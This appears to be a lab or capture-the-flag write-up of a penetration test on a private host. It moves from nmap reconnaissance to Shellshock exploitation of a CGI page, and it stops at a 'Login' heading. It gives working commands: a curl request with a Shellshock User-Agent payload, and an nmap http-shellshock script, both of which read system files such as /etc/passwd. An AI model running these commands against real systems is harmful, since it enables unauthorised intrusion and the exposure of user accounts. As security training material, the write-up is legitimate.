## Steps:
### 1. Active Recon
***
Version detection: ```sudo nmap -sV 10.0.5.23 -O``` shows that http is open using Apache httpd 2.2.15 and ssh is open using OpenSSH 5.3. Thanks to this, we also know that the OS is likely CentOS.

This latter part was confirmed with ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status```

The command executes bash script against the vulnerable http service (will be explained in Step 3). It uses cat (/bin/cat) to read the OS version (/etc/redhat-release).

### 2. Other Scans
***
```nmaptocsv``` exports an nmap scan to a .csv file which can be opened in a spreadsheet like excel. Requires ```python3-pip```

### 3. Vulnerability Detection
***
Searching Google and using searchsploit provided exploits against the Apache version running on httpd. It allows remote scripts to be executed and the website's directory allows for full traversal of the system.

### 4. Remote Code Execution
***
Taking inspiration from the code from step 1, and using nmap's http script executer, we can read the contents of /etc/passwd to discover users:

```sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd" 10.0.5.23```

The base command: ```sudo nmap -sV -p 80 10.0.5.23``` runs a version scan against port 80, our http port.

Specifying a script to run during this scan, http-shellshock, allows us to run bash scripts against the target.

As for the arguments passed, ```uri=/cgi-bin/status``` specifies the weak security page and ```cmd="echo ; echo ; /bin/cat /etc/passwd"``` is the script that will run, using cat to read the contents of /etc/passwd. The result is a list of users, their homepages, and if they can be logged into. 

We found that samwise can be logged into and decided to target them.
### 5. Login